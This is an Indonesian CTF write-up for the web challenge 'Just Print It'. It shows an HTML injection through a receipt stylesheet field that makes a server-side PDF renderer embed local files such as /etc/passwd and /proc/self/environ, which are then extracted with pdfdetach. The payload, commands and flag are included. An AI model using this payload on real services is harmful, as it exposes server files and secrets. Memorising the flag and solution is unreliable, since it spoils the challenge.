# Just Print It

## Pendahuluan
Soal ini merupakan kategori Web pada kompetisi Capture ITS Flag (CIF)

## Penyelesaian

Pada soal ini kita diberikan instance web yang merupakan tampilan web untuk sebuah toko grosir

![alt text](/assets/tokonota.png)

Yang menariknya dari web soal ini, untuk di bagian kanan ada rincian pesanan yang bakal terupdate saat memasukan produk ke dalam keranjang, dan saat tombol `Cetak Struk` di klik, tombol tersebut akan mendownload file pdf yang merupakan struknya. Tampilan struknya bisa terlihat pada gambar berikut

![alt text](/assets/contohstruk.png)

Mengapa ini menarik itu dikarenakan tepat diatas tombol untuk cetak struk, terdapat kotak input untuk `Pengaturan Tampilan Struk` yang opsional yang akan mengubah `receipt.css`. Pada webnya juga di kanan atas ada docs yang jika di klik akan menampilkan apa saja yang bisa diubah pada struknya

![alt text](/assets/webdocs.png)

Tetapi ini diabaikan saja, dikarenakan fitur untuk mengubah `receipt.css` ini membuka celah yang besar untuk melakukan HTML injection. Yang kita lakukan untuk melakukan exploitasinya yaitu dengan memasuki line code berikut di dalam input `receipt.css`nya

```
</style>
<a rel="attachment" href="file:///flag">x</a>
<a rel="attachment" href="file:///flag.txt">x</a>
<a rel="attachment" href="file:///etc/passwd">x</a>
<a rel="attachment" href="file:///proc/self/environ">x</a>
<a rel="attachment" href="file:///proc/self/cmdline">x</a>
<style>
```

Blok code tersebut berfungsi untuk memaksa parser atau renderer sisi server/klien agar membaca dan melampirkan file lokal dari sistem file server. Setelah memasukan blok kode tersebut dan klik tombol `Cetak Struk`, tampilan struknya akan terlihat sebagai berikut

![alt text](/assets/strukinjected.png)

Di dalam struknya sekarang terlihat beberapa tampilan baru yang memiliki tampilan `X` di bagian paling atas dengan warna teksnya biru, ini dikarenakan pada blok code `<style>` mengambil `href` dari file lokal servernya dengan tampilan `X`. Sekarang, untuk mendapatkan flagnya, tool yang kita gunakan adalah `pdfdetach`. Tool ini digunakan untuk menampilkan file bawaan dari file .pdf receiptnya dan mengambil (download) file bawaannya. Sebagai contoh, command yang dilakukan untuk mendapatkan flag pada soal ini yaitu

```
pdfdetach -list receipt.pdf
pdfdetach -saveall receipt.pdf
```

Dan untuk bukti pendapatan flagnya, bisa terlihat di gambar berikut

![alt text](/assets/flagstruk.png)

Dari gambar ini, kita bisa melihat file yang kebawa dari HTML injection itu sesuai dengan injectionnya, yang terdiri dari:
1. flag.txt
2. passwd
3. environ
4. cmdline

Dan setelah melihat listnya, kita `pdfdetach -saveall (nama).pdf` untuk mengunduh semua file bawaannya, bisa dilihat di line berikutnya saat melakukan `ls` bisa terlihat file bawaan yang terdownload. Dan terakhir, untuk mendapatkan flagnya, kita cukup melakukan `cat flag.txt`.

Flag dari soal ini pada instance kelompok kami yaitu

```
CIF(26){ca5HieR_7HoU6Ht_css_Was_5aFe_turNs_oU7_1t_r34d5_f146}
```